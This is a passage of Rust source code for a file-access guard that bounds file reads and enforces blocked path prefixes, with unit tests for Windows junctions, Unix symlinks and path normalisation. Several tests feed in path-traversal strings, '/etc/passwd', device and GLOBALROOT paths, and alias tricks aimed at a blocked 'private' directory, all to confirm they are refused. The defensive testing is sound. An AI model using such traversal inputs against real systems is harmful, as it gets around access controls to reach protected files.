/// separators, or `None`: the guard authorized exactly this spelling.
#[cfg(unix)]
fn unambiguous_absolute(path: &str) -> Option<PathBuf> {
    let canonical = PathBuf::from(path);
    let ambiguous = !canonical.is_absolute()
        || path.contains('\0')
        || canonical.components().any(|part| {
            matches!(
                part,
                std::path::Component::CurDir | std::path::Component::ParentDir
            )
        })
        || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str();
    (!ambiguous).then_some(canonical)
}

/// judge-e2e §0a step 5, on the opened file itself: a regular file owned by
/// `euid` with exactly one link. A file another user put in a shared folder,
/// or a second name for one of this user's files elsewhere, is refused.
#[cfg(unix)]
fn own_file_check(metadata: &std::fs::Metadata, euid: u32) -> Result<(), WrapperAccessError> {
    use std::os::unix::fs::MetadataExt;
    let refusal = if !metadata.is_file() {
        "own temporary file inspection requires a regular file"
    } else if metadata.uid() != euid {
        "own temporary file inspection requires a file owned by this user"
    } else if metadata.nlink() != 1 {
        "own temporary file inspection requires a file with a single link"
    } else {
        return Ok(());
    };
    Err(WrapperAccessError::Transport(refusal.into()))
}

/// An opened regular file read through the bounded projection honoring `bounds`,
/// reporting whether the cap cut it and its size from the same handle (U12, W-10).
pub(crate) fn capped_opened_file_with(
    file: std::fs::File,
    bounds: FileReadBounds,
) -> std::io::Result<JudgeToolResponse> {
    if bounds.max_lines.is_none() {
        return whole_opened_file(file, bounds.max_bytes);
    }
    let size = file.metadata().ok().map(|metadata| metadata.len());
    let (content, truncated, ends_with_newline) = read_file_capped_with(file, size, bounds)?;
    let mut response = JudgeToolResponse::file(content, truncated, size);
    response.ends_with_newline = ends_with_newline;
    Ok(response)
}

/// Round 3, A: an opened executed file read whole up to `max_bytes` (no line
/// cap), its lines normalised as the bounded projection does, and whether
/// anything was left out (the file is longer, or the cap cut it). A cut never
/// splits a UTF-8 scalar; invalid bytes are shown lossily with the note.
fn whole_opened_file(file: std::fs::File, max_bytes: usize) -> std::io::Result<JudgeToolResponse> {
    use std::io::Read;
    let size = file.metadata().ok().map(|metadata| metadata.len());
    let mut bytes = Vec::new();
    // One more scalar than the cap, so a file of exactly `max_bytes` is whole.
    file.take(max_bytes as u64 + 4).read_to_end(&mut bytes)?;
    let cut = bytes.len() > max_bytes || size.is_some_and(|size| size > bytes.len() as u64);
    bytes.truncate(max_bytes);
    let ends_with_newline = (!cut).then(|| bytes.ends_with(b"\n"));
    let (lossy, text) = match std::str::from_utf8(&bytes) {
        Ok(text) => (false, text.to_string()),
        // Only the cut's own split scalar at the end: drop it.
        Err(error) if cut && error.error_len().is_none() => (
            false,
            std::str::from_utf8(&bytes[..error.valid_up_to()])
                .expect("validated UTF-8 prefix before the whole-read boundary")
                .to_string(),
        ),
        Err(_) => {
            let lossy = String::from_utf8_lossy(&bytes);
            (
                true,
                lossy.strip_suffix('\u{FFFD}').unwrap_or(&lossy).to_string(),
            )
        }
    };
    let text = text.lines().collect::<Vec<_>>().join("\n");
    let content = if lossy {
        format!("{NON_UTF8_NOTE}\n{text}")
    } else {
        text
    };
    let mut response = JudgeToolResponse::file(content, cut, size);
    response.ends_with_newline = ends_with_newline;
    Ok(response)
}

/// The bounded projection alone (the tests pin it against
/// [`cap_file_content`]).
#[cfg(test)]
fn read_file_content(reader: impl std::io::Read) -> std::io::Result<String> {
    read_file_capped_with(reader, None, FileReadBounds::DEFAULT).map(|(content, _, _)| content)
}

/// [`read_file_content`] plus whether anything was left out: the bounded
/// read stopped before the end of a `size`-byte file (or, size unknown, hit
/// its limit), or the line/byte cap dropped text.
fn read_file_capped_with(
    reader: impl std::io::Read,
    size: Option<u64>,
    bounds: FileReadBounds,
) -> std::io::Result<(String, bool, Option<bool>)> {
    use std::io::Read;

    // CRLF endings can lose one CR per line during line normalization; bound
    // that allowance by `max_bytes` so a huge explicit line limit can never
    // amplify read allocation beyond `2 * max_bytes + 4`.
    let crlf_allowance = bounds
        .max_lines
        .unwrap_or(bounds.max_bytes)
        .min(bounds.max_bytes);
    let read_limit = bounds
        .max_bytes
        .saturating_add(crlf_allowance)
        .saturating_add(4);
    let mut bytes = Vec::new();
    reader.take(read_limit as u64).read_to_end(&mut bytes)?;
    let unread = match size {
        Some(size) => size > bytes.len() as u64,
        None => bytes.len() == read_limit,
    };
    let content = match std::str::from_utf8(&bytes) {
        Ok(content) => content,
        Err(error) if bytes.len() == read_limit && error.error_len().is_none() => {
            std::str::from_utf8(&bytes[..error.valid_up_to()])
                .expect("validated UTF-8 prefix before the bounded-read boundary")
        }
        // Invalid bytes must not hide a file from the judge (one stray byte
        // would otherwise withhold a whole script): decode lossily and say so.
        Err(_) => {
            let lossy = String::from_utf8_lossy(&bytes);
            let lossy = lossy.strip_suffix('\u{FFFD}').unwrap_or(&lossy);
            let truncated = unread || cap_cuts_with(lossy, bounds);
            return Ok((
                format!("{NON_UTF8_NOTE}\n{}", cap_file_content_with(lossy, bounds)),
                truncated,
                (!truncated).then(|| bytes.ends_with(b"\n")),
            ));
        }
    };
    let truncated = unread || cap_cuts_with(content, bounds);
    Ok((
        cap_file_content_with(content, bounds),
        truncated,
        (!truncated).then(|| bytes.ends_with(b"\n")),
    ))
}

/// First line of a file read that contained invalid UTF-8.
pub const NON_UTF8_NOTE: &str = "[file contains non-UTF-8 bytes; shown with U+FFFD replacements]";

fn derive_directory_entries(path: &str, files: &HashMap<String, String>) -> Option<Vec<String>> {
    let normalized = normalize_prefix(path);
    let prefix = if normalized.is_empty() {
        String::new()
    } else {
        format!("{}/", normalized.trim_end_matches('/'))
    };
    let entries = files
        .keys()
        .filter_map(|file| {
            normalize_prefix(file)
                .strip_prefix(&prefix)
                .map(str::to_string)
        })
        .filter_map(|rest| rest.split('/').next().map(str::to_string))
        .filter(|entry| !entry.is_empty())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect::<Vec<_>>();
    if entries.is_empty() {
        None
    } else {
        Some(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn workspace_relative_memory_does_not_climb_past_probe_errors() {
        for code in [5, 32, 123, 1921] {
            let mut probes = 0;
            let error = windows_policy_path_from_existing_ancestor_with(
                Path::new("workspace/missing/leaf"),
                |_| {
                    probes += 1;
                    Err(std::io::Error::from_raw_os_error(code))
                },
                |_| panic!("an uncertain ancestor must not be resolved or skipped"),
            )
            .unwrap_err();
            assert_eq!(error.raw_os_error(), Some(code));
            assert_eq!(probes, 1);
        }
    }

    #[test]
    fn workspace_relative_memory_stops_at_existing_unresolvable_ancestor() {
        for code in [2, 3, 5, 1921] {
            let mut probes = 0;
            let mut resolutions = 0;
            let error = windows_policy_path_from_existing_ancestor_with(
                Path::new("workspace/alias/missing"),
                |path| {
                    probes += 1;
                    if path.ends_with("missing") {
                        Err(std::io::Error::from_raw_os_error(3))
                    } else {
                        Ok(())
                    }
                },
                |path| {
                    resolutions += 1;
                    assert!(path.ends_with("alias"));
                    Err(std::io::Error::from_raw_os_error(code))
                },
            )
            .unwrap_err();
            assert_eq!(error.raw_os_error(), Some(code));
            assert_eq!(probes, 2);
            assert_eq!(resolutions, 1);
        }
    }

    #[test]
    fn workspace_relative_memory_appends_missing_suffix_only_to_directory() {
        for directory in [true, false] {
            let result = windows_policy_path_from_existing_ancestor_with(
                Path::new("workspace/virtual/leaf"),
                |path| {
                    if path == Path::new("workspace") {
                        Ok(())
                    } else {
                        Err(std::io::Error::from_raw_os_error(2))
                    }
                },
                |_| Ok((PathBuf::from("resolved"), directory)),
            );
            if directory {
                assert_eq!(result.unwrap(), Path::new("resolved/virtual/leaf"));
            } else {
                assert_eq!(result.unwrap_err().kind(), std::io::ErrorKind::InvalidInput);
            }
        }
    }

    #[test]
    fn workspace_relative_memory_bounds_missing_ancestor_walk() {
        let mut path = PathBuf::from("workspace");
        for _ in 0..MAX_WINDOWS_POLICY_ANCESTORS {
            path.push("missing");
        }
        let mut probes = 0;
        let error = windows_policy_path_from_existing_ancestor_with(
            &path,
            |_| {
                probes += 1;
                Err(std::io::Error::from_raw_os_error(3))
            },
            |_| panic!("no existing ancestor was found within the bound"),
        )
        .unwrap_err();
        assert_eq!(probes, MAX_WINDOWS_POLICY_ANCESTORS);
        assert_eq!(error.kind(), std::io::ErrorKind::InvalidInput);
    }

    #[cfg(windows)]
    mod relative_memory_windows {
        use super::*;
        use std::ffi::c_void;
        use std::os::windows::fs::{MetadataExt, OpenOptionsExt};
        use std::os::windows::io::AsRawHandle;
        use windows_sys::Win32::Foundation::HANDLE;
        use windows_sys::Win32::Storage::FileSystem::{
            FILE_ATTRIBUTE_REPARSE_POINT, FILE_FLAG_BACKUP_SEMANTICS, FILE_FLAG_OPEN_REPARSE_POINT,
        };
        use windows_sys::Win32::System::SystemServices::IO_REPARSE_TAG_MOUNT_POINT;

        // Keep the synchronous test-only ABI local: adding Win32_System_IO or
        // Wdk feature dependencies is unnecessary for this one null-overlapped
        // call. The signature and control code match windows-sys 0.61.2.
        #[link(name = "kernel32")]
        unsafe extern "system" {
            #[link_name = "DeviceIoControl"]
            fn device_io_control(
                device: HANDLE,
                code: u32,
                input: *const c_void,
                input_size: u32,
                output: *mut c_void,
                output_size: u32,
                returned: *mut u32,
                overlapped: *mut c_void,
            ) -> i32;
        }

        fn create_junction(alias: &Path, target: &Path) {
            const FSCTL_SET_REPARSE_POINT: u32 = 0x0009_00a4;
            let target = target.to_str().expect("UTF-8 private fixture target");
            let target = target.strip_prefix(r"\\?\").unwrap_or(target);
            assert!(has_windows_drive_prefix(target) && target[2..].starts_with('\\'));
            let substitute = format!(r"\??\{target}").encode_utf16().collect::<Vec<_>>();
            let print = target.encode_utf16().collect::<Vec<_>>();
            let substitute_length = u16::try_from(substitute.len() * 2).unwrap();
            let print_length = u16::try_from(print.len() * 2).unwrap();
            let print_offset = u16::try_from((substitute.len() + 1) * 2).unwrap();
            let data_length = u16::try_from(8 + (substitute.len() + print.len() + 2) * 2).unwrap();
            let mut buffer = Vec::new();
            buffer.extend_from_slice(&IO_REPARSE_TAG_MOUNT_POINT.to_le_bytes());
            // REPARSE_DATA_BUFFER header, then the mount-point offsets/lengths.
            for field in [
                data_length,
                0,
                0,
                substitute_length,
                print_offset,
                print_length,
            ] {
                buffer.extend_from_slice(&field.to_le_bytes());
            }
            for unit in substitute
                .into_iter()
                .chain(std::iter::once(0))
                .chain(print)
                .chain(std::iter::once(0))
            {
                buffer.extend_from_slice(&unit.to_le_bytes());
            }
            assert_eq!(buffer.len(), usize::from(data_length) + 8);
            assert!(buffer.len() <= 16 * 1024);
            std::fs::create_dir(alias).expect("create a new private junction directory");
            let file = std::fs::OpenOptions::new()
                .read(true)
                .write(true)
                .custom_flags(FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS)
                .open(alias)
                .expect("open the private junction directory itself");
            let mut returned = 0;
            // SAFETY: the owned directory handle and initialized input bytes
            // outlive this synchronous call; output/OVERLAPPED are null and
            // returned is writable. The buffer encodes a bounded mount point.
            let ok = unsafe {
                device_io_control(
                    file.as_raw_handle(),
                    FSCTL_SET_REPARSE_POINT,
                    buffer.as_ptr().cast(),
                    u32::try_from(buffer.len()).unwrap(),
                    std::ptr::null_mut(),
                    0,
                    &mut returned,
                    std::ptr::null_mut(),
                )
            };
            assert_ne!(
                ok,
                0,
                "create fixture junction: {}",
                std::io::Error::last_os_error()
            );
            assert_ne!(
                std::fs::symlink_metadata(alias).unwrap().file_attributes()
                    & FILE_ATTRIBUTE_REPARSE_POINT,
                0
            );
        }

        fn memory_canaries(
            root: &Path,
            blocked: &Path,
            file: &str,
            directory: &str,
        ) -> LoopbackWrapper {
            LoopbackWrapper::with_config(
                WrapperConfig::for_workspace(root)
                    .with_blocked_prefixes(vec![blocked.to_str().unwrap().to_string()]),
            )
            .with_file(file, "file memory canary")
            .with_directory(directory, vec!["directory memory canary".into()])
        }

        async fn assert_denied(
            wrapper: &LoopbackWrapper,
            blocked: &Path,
            file: &str,
            directory: &str,
        ) {
            let expected = blocked.to_str().unwrap();
            assert!(matches!(
                wrapper.read_file(file).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == expected
            ));
            assert!(matches!(
                wrapper.list_directory(directory).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == expected
            ));
        }

        #[tokio::test]
        async fn workspace_relative_memory_blocks_missing_children_through_junction() {
            let fixture = tempfile::tempdir().unwrap();
            let root = std::fs::canonicalize(fixture.path()).unwrap();
            let private = root.join("private");
            std::fs::create_dir(&private).unwrap();
            create_junction(&root.join("alias"), &private);
            assert_eq!(std::fs::canonicalize(root.join("alias")).unwrap(), private);
            assert!(!private.join("missing.txt").exists());
            assert!(!private.join("missing-dir").exists());
            let (file, directory) = ("alias/missing.txt", "alias/missing-dir");
            let wrapper = memory_canaries(&root, &private, file, directory);
            assert_denied(&wrapper, &private, file, directory).await;
        }

        #[tokio::test]
        async fn workspace_relative_memory_resolves_missing_blocked_prefix_alias() {
            let fixture = tempfile::tempdir().unwrap();
            let root = std::fs::canonicalize(fixture.path()).unwrap();
            let private = root.join("private");
            std::fs::create_dir(&private).unwrap();
            create_junction(&root.join("alias"), &private);
            let blocked = root.join("alias/not-created");
            let (file, directory) = ("private/not-created/file", "private/not-created/directory");
            let wrapper = memory_canaries(&root, &blocked, file, directory);
            assert_denied(&wrapper, &blocked, file, directory).await;
        }

        #[tokio::test]
        async fn workspace_relative_memory_preserves_valid_missing_leaves_and_keys() {
            let fixture = tempfile::tempdir().unwrap();
            let root = std::fs::canonicalize(fixture.path()).unwrap();
            let allowed = root.join("allowed");
            std::fs::create_dir(&allowed).unwrap();
            create_junction(&root.join("alias"), &allowed);
            let blocked = root.join("private");
            for (workspace, file, directory) in [
                (root.clone(), "new/file", "new/directory"),
                (root.clone(), "./alias/new/file", "./alias/new/directory"),
                (root.join("virtual-workspace"), "new/file", "new/directory"),
            ] {
                let wrapper = memory_canaries(&workspace, &blocked, file, directory);
                assert_eq!(
                    wrapper.read_file(file).await.unwrap().content,
                    "file memory canary"
                );
                assert_eq!(
                    wrapper.list_directory(directory).await.unwrap().content,
                    "directory memory canary"
                );
            }
        }

        #[tokio::test]
        async fn workspace_relative_memory_refuses_dangling_and_file_ancestors() {
            let fixture = tempfile::tempdir().unwrap();
            let root = std::fs::canonicalize(fixture.path()).unwrap();
            create_junction(&root.join("dangling"), &root.join("absent-target"));
            assert!(std::fs::symlink_metadata(root.join("dangling")).is_ok());
            assert!(std::fs::canonicalize(root.join("dangling")).is_err());
            std::fs::write(root.join("not-directory"), "ordinary file").unwrap();
            let blocked = root.join("private");
            for ancestor in ["dangling", "not-directory"] {
                let file = format!("{ancestor}/missing.txt");
                let directory = format!("{ancestor}/missing-dir");
                let wrapper = memory_canaries(&root, &blocked, &file, &directory);
                assert_denied(&wrapper, &blocked, &file, &directory).await;
            }
            // An unresolved configured alias must not silently disappear from
            // policy while an unrelated missing memory key is being admitted.
            let blocked = root.join("dangling/missing-prefix");
            let (file, directory) = ("allowed/missing.txt", "allowed/missing-dir");
            let wrapper = memory_canaries(&root, &blocked, file, directory);
            assert_denied(&wrapper, &blocked, file, directory).await;
        }

        #[tokio::test]
        async fn workspace_relative_memory_refuses_ambiguous_junction_ancestor() {
            let fixture = tempfile::tempdir().unwrap();
            // canonicalize gives a verbatim root, so this creates the actual
            // trailing-dot directory instead of a normalized Win32 alias.
            let root = std::fs::canonicalize(fixture.path()).unwrap();
            let ambiguous = root.join("ambiguous.");
            std::fs::create_dir(&ambiguous).unwrap();
            let ambiguous = std::fs::canonicalize(&ambiguous).unwrap();
            assert!(normalize_windows_path(ambiguous.to_str().unwrap()).is_err());
            create_junction(&root.join("alias"), &ambiguous);
            let blocked = root.join("private");
            let (file, directory) = ("alias/missing.txt", "alias/missing-dir");
            let wrapper = memory_canaries(&root, &blocked, file, directory);
            assert_denied(&wrapper, &blocked, file, directory).await;
            let blocked = root.join("alias/missing-prefix");
            let (file, directory) = ("allowed/missing.txt", "allowed/missing-dir");
            let wrapper = memory_canaries(&root, &blocked, file, directory);
            assert_denied(&wrapper, &blocked, file, directory).await;
        }
    }

    #[test]
    fn workspace_relative_binding_accepts_only_explicit_windows_roots() {
        for root in [
            r"C:\workspace",
            r"\\?\C:\workspace",
            r"\\server\share\workspace",
            r"\\?\UNC\server\share\workspace",
        ] {
            for request in ["src/lib.rs", r"src\lib.rs", "./src", "."] {
                assert!(
                    windows_can_bind_workspace_relative(request, root),
                    "ordinary relative request rejected: {request:?}, {root:?}"
                );
            }
        }
        for root in [
            "",
            "workspace",
            r"\workspace",
            r"C:workspace",
            r"C:\workspace.",
            r"C:\workspace:stream",
            r"\\server",
            r"\\.\C:\workspace",
            r"\\?\GLOBALROOT\Device\HarddiskVolume1\workspace",
        ] {
            assert!(
                !windows_can_bind_workspace_relative("src/lib.rs", root),
                "uncertain workspace root accepted: {root:?}"
            );
        }
    }

    #[test]
    fn workspace_relative_binding_excludes_traversal_and_ambiguous_names() {
        for request in [
            "",
            r"\src\file",
            "/src/file",
            r"C:src\file",
            r"C:\src\file",
            r"\\server\share\file",
            "../outside",
            r"..\outside",
            "src/../src/file",
            r"src\..\private\key",
            "src/../../outside",
            "NUL",
            "CON.txt",
            "src/key:stream",
            "src/trailing.",
            "src/trailing ",
            "src/*",
            "src/\0key",
            r"\\.\NUL",
            r"\\?\GLOBALROOT\Device\HarddiskVolume1\key",
        ] {
            assert!(
                !windows_can_bind_workspace_relative(request, r"C:\workspace"),
                "request was incorrectly workspace-bound: {request:?}"
            );
        }
    }

    #[tokio::test]
    async fn workspace_relative_binding_preserves_memory_keys_and_component_policy() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        let blocked = root.join("private").to_str().unwrap().to_string();
        let absolute_key = root.join("src/lib.rs").to_str().unwrap().to_string();
        #[cfg(windows)]
        assert_eq!(
            blocked_prefix_match("src/lib.rs", std::slice::from_ref(&blocked)),
            Some(blocked.clone())
        );
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked.clone()]),
        )
        .with_file("./src/lib.rs", "original request spelling")
        .with_file("src/lib.rs", "plain relative key")
        .with_file(absolute_key, "absolute key must not replace relative key")
        .with_file("private/key", "blocked memory canary")
        .with_file("src/../private/key", "blocked traversal canary")
        .with_file("private_evil/key", "safe sibling")
        .with_directory("./src", vec!["original-entry".into()])
        .with_directory("src", vec!["plain-entry".into()])
        .with_directory("private", vec!["blocked-entry".into()])
        .with_directory("src/../private", vec!["blocked-traversal-entry".into()])
        .with_directory("private_evil", vec!["sibling-entry".into()]);

        for (request, expected) in [
            ("./src/lib.rs", "original request spelling"),
            ("src/lib.rs", "plain relative key"),
            ("private_evil/key", "safe sibling"),
        ] {
            assert_eq!(wrapper.read_file(request).await.unwrap().content, expected);
        }
        for (request, expected) in [
            ("./src", "original-entry"),
            ("src", "plain-entry"),
            ("private_evil", "sibling-entry"),
        ] {
            assert_eq!(
                wrapper.list_directory(request).await.unwrap().content,
                expected
            );
        }
        for request in ["private/key", "src/../private/key"] {
            assert!(matches!(
                wrapper.read_file(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
        for request in ["private", "src/../private"] {
            assert!(matches!(
                wrapper.list_directory(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
    }

    #[tokio::test]
    async fn workspace_relative_binding_filesystem_checks_policy_before_reads() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        std::fs::create_dir(root.join("src")).unwrap();
        std::fs::create_dir(root.join("private")).unwrap();
        std::fs::write(root.join("src/lib.rs"), "safe file").unwrap();
        std::fs::write(root.join("private/key"), "blocked file canary").unwrap();
        let blocked = root.join("private").to_str().unwrap().to_string();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root.clone()).with_blocked_prefixes(vec![blocked.clone()]),
        );

        assert_eq!(
            wrapper.read_file("src/lib.rs").await.unwrap().content,
            "safe file"
        );
        assert_eq!(
            wrapper.list_directory("src").await.unwrap().content,
            "lib.rs"
        );
        assert_eq!(
            wrapper
                .read_file(root.join("src/lib.rs").to_str().unwrap())
                .await
                .unwrap()
                .content,
            "safe file"
        );
        for request in ["private/key", "src/../private/key"] {
            assert!(matches!(
                wrapper.read_file(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
        for request in ["private", "src/../private"] {
            assert!(matches!(
                wrapper.list_directory(request).await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
    }

    #[cfg(windows)]
    #[tokio::test]
    async fn workspace_relative_binding_rejects_uncertain_requests_before_memory() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        let blocked = root.join("private").to_str().unwrap().to_string();
        for request in [
            "",
            r"\src\file",
            "/src/file",
            r"C:src\file",
            "../outside",
            r"..\outside",
            "src/../src/file",
            "src/../../private/key",
            "NUL",
            "CON.txt",
            "src/key:stream",
            "src/trailing.",
            "src/trailing ",
            "src/*",
            "src/\0key",
            r"\\.\NUL",
            r"\\?\GLOBALROOT\Device\HarddiskVolume1\key",
        ] {
            let wrapper = LoopbackWrapper::with_config(
                WrapperConfig::for_workspace(root.clone())
                    .with_blocked_prefixes(vec![blocked.clone()]),
            )
            .with_file(request, "must not return memory file")
            .with_directory(request, vec!["must not return memory listing".into()]);
            assert!(
                matches!(
                    wrapper.read_file(request).await,
                    Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
                ),
                "read accepted {request:?}"
            );
            assert!(
                matches!(
                    wrapper.list_directory(request).await,
                    Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
                ),
                "listing accepted {request:?}"
            );
        }
    }

    #[cfg(windows)]
    #[tokio::test]
    async fn workspace_relative_binding_requires_resolved_explicit_root() {
        for root in [
            None,
            Some(""),
            Some("workspace"),
            Some(r"\workspace"),
            Some(r"C:workspace"),
            Some(r"C:\workspace."),
            Some(r"C:\workspace:stream"),
            Some(r"\\.\C:\workspace"),
            Some(r"\\?\GLOBALROOT\Device\HarddiskVolume1\workspace"),
        ] {
            let blocked = r"C:\private".to_string();
            let wrapper = LoopbackWrapper::with_config(WrapperConfig {
                workspace_root: root.map(PathBuf::from),
                blocked_prefixes: vec![blocked.clone()],
            })
            .with_file("src/lib.rs", "must not return memory file")
            .with_directory("src", vec!["must not return memory listing".into()]);
            assert!(
                matches!(
                    wrapper.read_file("src/lib.rs").await,
                    Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
                ),
                "read accepted root {root:?}"
            );
            assert!(
                matches!(
                    wrapper.list_directory("src").await,
                    Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
                ),
                "listing accepted root {root:?}"
            );
        }
    }

    #[cfg(windows)]
    #[tokio::test]
    async fn workspace_relative_binding_keeps_invalid_prefixes_fail_closed() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        for blocked in [
            "private",
            r"\private",
            r"C:private",
            "%UNCLOSED",
            r"\\.\NUL",
            root.to_str().unwrap(),
        ] {
            let wrapper = LoopbackWrapper::with_config(
                WrapperConfig::for_workspace(root.clone()).with_blocked_prefixes(vec![
                    root.join("unrelated").to_str().unwrap().to_string(),
                    blocked.to_string(),
                ]),
            )
            .with_file("src/lib.rs", "must not return memory file")
            .with_directory("src", vec!["must not return memory listing".into()]);
            assert!(matches!(
                wrapper.read_file("src/lib.rs").await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
            assert!(matches!(
                wrapper.list_directory("src").await,
                Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
            ));
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn workspace_relative_binding_symlink_targets_cannot_hit_memory() {
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        let private = root.join("private");
        std::fs::create_dir(&private).unwrap();
        std::fs::write(private.join("key"), "blocked file canary").unwrap();
        std::os::unix::fs::symlink(&private, root.join("alias")).unwrap();
        let blocked = private.to_str().unwrap().to_string();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked.clone()]),
        )
        .with_file("alias/key", "must not return memory file")
        .with_directory("alias", vec!["must not return memory listing".into()]);
        assert!(matches!(
            wrapper.read_file("alias/key").await,
            Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
        ));
        assert!(matches!(
            wrapper.list_directory("alias").await,
            Err(WrapperAccessError::BlockedPrefix { prefix, .. }) if prefix == blocked
        ));
    }

    #[test]
    fn root_prefix_blocks_absolute_paths() {
        #[cfg(windows)]
        let (root, absolute) = (r"C:\", r"C:\etc\passwd");
        #[cfg(not(windows))]
        let (root, absolute) = ("/", "/etc/passwd");
        let blocked = vec![root.to_string()];

        assert_eq!(
            blocked_prefix_match(absolute, &blocked),
            Some(root.to_string())
        );
        #[cfg(not(windows))]
        assert_eq!(blocked_prefix_match("relative/path", &blocked), None);
        #[cfg(windows)]
        {
            // Unresolved Windows requests still fail closed under a nonempty policy.
            assert_eq!(
                blocked_prefix_match("relative/path", &blocked),
                Some(root.to_string())
            );
            assert_eq!(blocked_prefix_match(r"D:\etc\passwd", &blocked), None);
        }
    }

    #[test]
    fn non_utf8_files_are_shown_lossily_with_a_note() {
        let content =
            read_file_content(&b"echo caf\xe9 mw-latin1-body\n\x00\xff tail\n"[..]).unwrap();
        assert!(content.starts_with(NON_UTF8_NOTE), "{content}");
        assert!(content.contains("caf\u{FFFD} mw-latin1-body"), "{content}");
        assert!(content.contains("tail"), "{content}");
    }

    #[test]
    fn cap_uses_utf8_boundary() {
        let capped = cap_file_content(&"é".repeat(10_000));

        assert!(capped.len() <= MAX_FILE_BYTES);
        assert!(capped.is_char_boundary(capped.len()));
    }

    #[test]
    fn filesystem_reads_are_bounded_even_for_an_infinite_synthetic_reader() {
        use std::cell::Cell;
        use std::io::Read;
        struct SyntheticReader<'a>(&'a Cell<usize>);
        impl Read for SyntheticReader<'_> {
            fn read(&mut self, buffer: &mut [u8]) -> std::io::Result<usize> {
                assert!(self.0.get() + buffer.len() <= MAX_FILE_BYTES + MAX_FILE_LINES + 4);
                buffer.fill(b'a');
                self.0.set(self.0.get() + buffer.len());
                Ok(buffer.len())
            }
        }
        let read = Cell::new(0);
        let result = read_file_content(SyntheticReader(&read)).unwrap();
        assert_eq!(result, "a".repeat(MAX_FILE_BYTES));
        assert_eq!(read.get(), MAX_FILE_BYTES + MAX_FILE_LINES + 4);
    }

    #[test]
    fn bounded_reads_preserve_line_endings_and_utf8_projection() {
        for content in [
            "é€𐀀".repeat(MAX_FILE_BYTES),
            "abc\r\n".repeat(MAX_FILE_LINES + 100),
            format!(
                "{}{}",
                "\r\n".repeat(MAX_FILE_LINES - 1),
                "é".repeat(MAX_FILE_BYTES)
            ),
            "a".repeat(MAX_FILE_BYTES * 2),
            "é".repeat(MAX_FILE_BYTES + MAX_FILE_LINES + 3),
            "last line\r\n".to_owned(),
        ] {
            assert_eq!(
                read_file_content(content.as_bytes()).unwrap(),
                cap_file_content(&content)
            );
        }
        // Invalid UTF-8 is shown lossily with a note, never withheld (a
        // stray byte must not hide a script from the judge).
        assert_eq!(
            read_file_content(&b"invalid \xff"[..]).unwrap(),
            format!("{NON_UTF8_NOTE}\ninvalid ")
        );
        assert_eq!(
            read_file_content(&b"incomplete \xc3"[..]).unwrap(),
            format!("{NON_UTF8_NOTE}\nincomplete ")
        );
    }

    #[test]
    fn test_path_safe_evil_does_not_match_safe() {
        // A sibling name must not match the blocked component on either platform.
        #[cfg(windows)]
        let (safe, sibling, child) = (
            r"C:\mw-policy-fixture\safe",
            r"C:\mw-policy-fixture\safe_evil",
            r"C:\mw-policy-fixture\safe\file.txt",
        );
        #[cfg(not(windows))]
        let (safe, sibling, child) = ("/tmp/safe", "/tmp/safe_evil", "/tmp/safe/file.txt");
        let blocked = vec![safe.to_string()];
        assert_eq!(blocked_prefix_match(sibling, &blocked), None);
        assert_eq!(
            blocked_prefix_match(child, &blocked),
            Some(safe.to_string())
        );
        assert_eq!(blocked_prefix_match(safe, &blocked), Some(safe.to_string()));
    }

    #[tokio::test]
    async fn memory_lookups_check_workspace_bound_paths_and_keep_the_original_keys() {
        let root = std::env::temp_dir().join(format!("mw-policy-workspace-{}", std::process::id()));
        let blocked = root.join("private").to_string_lossy().into_owned();
        let wrapper = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(root).with_blocked_prefixes(vec![blocked]),
        )
        .with_file("private/key.txt", "private fixture")
        .with_file("src/lib.rs", "safe fixture")
        .with_directory("private", vec!["key.txt".to_string()])
        .with_directory("src", vec!["lib.rs".to_string()]);

        assert!(matches!(
            wrapper.read_file("private/key.txt").await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
        assert!(matches!(
            wrapper.list_directory("private").await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
        assert_eq!(
            wrapper.read_file("src/lib.rs").await.unwrap().content,
            "safe fixture"
        );
        assert_eq!(
            wrapper.list_directory("src").await.unwrap().content,
            "lib.rs"
        );
    }

    /// Reviewer U12 (W-10 = G-2 = WR-1): the 800-line/32 KiB cap is never silent.
    /// A capped read says so on the wire (`truncated` + `total_bytes`), from
    /// memory and from the filesystem; a complete read says it's complete.
    #[tokio::test]
    async fn u12_a_capped_read_reports_truncated_and_the_total_size() {
